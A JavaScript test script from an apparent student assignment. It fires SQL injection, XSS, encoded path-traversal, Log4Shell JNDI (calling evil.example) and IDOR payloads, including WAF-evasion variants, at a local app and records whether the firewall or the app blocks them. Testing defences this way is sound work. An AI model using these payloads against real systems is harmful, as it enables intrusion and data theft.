// Assignment 2, step 5: show an attack the WAF stops, then try the same idea in another form.
// Run: node tests/waf-demo.mjs   (prints a table; used as evidence in the report)
// Logged in as alice, so a request that gets past the WAF reaches the real application logic.
import { request, login, readEnv } from './lib.mjs';

const env = readEnv();
const { tokens } = await login('alice', env.DEMO_PASSWORD_ALICE);
const auth = { Authorization: `Bearer ${tokens.access_token}` };
const search = (from) => `/api/messages/search?from=${from}`;
const enc = encodeURIComponent;

const attempts = [
  ['Control', 'benign search (must be 200)', { path: search('bob') }],
  // [name, form, path or body]
  ['SQLi', 'classic', { path: search(enc("alice' OR '1'='1' --")) }],
  ['SQLi', 'UNION', { path: search(enc("x' UNION SELECT username,sub FROM users--")) }],
  ['SQLi', 'comment-obfuscated', { path: search(enc("alice'/**/oR/**/'a'='a")) }],
  ['SQLi', 'double URL-encoded', { path: search(enc(enc("alice' OR 1=1--"))) }],
  ['SQLi', 'fullwidth quotes (Unicode)', { path: search(enc('alice＇ OR ＇1＇=＇1')) }],
  ['SQLi', 'in JSON body (POST)', { body: { recipient: "bob'||(SELECT 1)||'", lineNumber: 1, ciphertext: 'A', mac: '0'.repeat(64) } }],
  ['XSS', 'script tag', { path: '/?q=' + enc('<script>alert(document.cookie)</script>') }],
  ['XSS', 'event handler', { path: '/?q=' + enc('<img src=x onerror=alert(1)>') }],
  ['XSS', 'script tag in JSON body (POST)', { body: { recipient: 'bob', lineNumber: 7, ciphertext: '<script>alert(document.cookie)</script>', mac: '0'.repeat(64) } }],
  ['XSS', 'event handler in JSON body (POST)', { body: { recipient: 'bob', lineNumber: 9, ciphertext: '<img src=x onerror=alert(1)>', mac: '0'.repeat(64) } }],
  ['HTML', 'harmless tag in JSON body (POST)', { body: { recipient: 'bob', lineNumber: 11, ciphertext: '<b>HI</b>', mac: '0'.repeat(64) } }],
  ['Path traversal', 'encoded, above the web root', { path: '/js/..%2f..%2f..%2fetc%2fpasswd' }],
  ['Path traversal', 'encoded, inside the API path', { path: '/api/messages/x%2f..%2f..%2fetc%2fpasswd' }],
  ['Log4Shell', 'JNDI string', { path: '/?x=' + enc('${jndi:ldap://evil.example/a}') }],
  ['Business logic', "other user's message id (IDOR)", { path: '/api/messages/00000000-0000-0000-0000-000000000001' }],
  ['Business logic', 'forged MAC, valid syntax', { body: { recipient: 'bob', lineNumber: 99999, ciphertext: 'ABC', mac: '0'.repeat(64) } }],
];

// Who answered? Decided by the response itself, not by the status code alone: the API always answers with
// RFC 9457 problem details (application/problem+json); BunkerWeb and its nginx answer with their own HTML page.
function who(r) {
  const fromApp = /application\/(problem\+)?json/.test(r.headers['content-type'] || '');
  if (r.status < 400) return `passed (${r.status})`;
  if (fromApp) {
    return r.status === 400 ? 'app: input validation'
      : r.status === 404 ? 'app: PDP / not found'
        : `app (${r.status})`;
  }
  return r.status === 403 ? 'WAF (CRS)'
    : r.status === 400 ? 'WAF: nginx (invalid URL)'
      : r.status === 429 ? 'WAF: rate limit'
        : `WAF (${r.status})`;
}

const rows = [];
for (const [attack, form, a] of attempts) {
  const r = a.body
    ? await request('https://app.localhost/api/messages', {
      method: 'POST', headers: { ...auth, 'Content-Type': 'application/json' }, body: JSON.stringify(a.body),
    })
    : await request(`https://app.localhost${a.path}`, { headers: a.path.startsWith('/api/') ? auth : {} });
  rows.push({ attack, form, status: r.status, stoppedBy: who(r) });
}
rows.push(...[await request(`https://app.localhost${search('bob')}`, { headers: auth })]
  .map((r) => ({ attack: 'Control', form: 'benign search again (must be 200)', status: r.status, stoppedBy: r.status === 200 ? 'passed (200)' : `BLOCKED (${r.status})` })));
console.table(rows);
// A 403 only means "CRS" if the same client is still allowed afterwards (otherwise it may be a bad-behaviour ban).
if (rows[0].status !== 200 || rows.at(-1).status !== 200) {
  console.error('Control requests were not 200: the table is not valid evidence (rate limit or ban?).');
  process.exit(1);
}
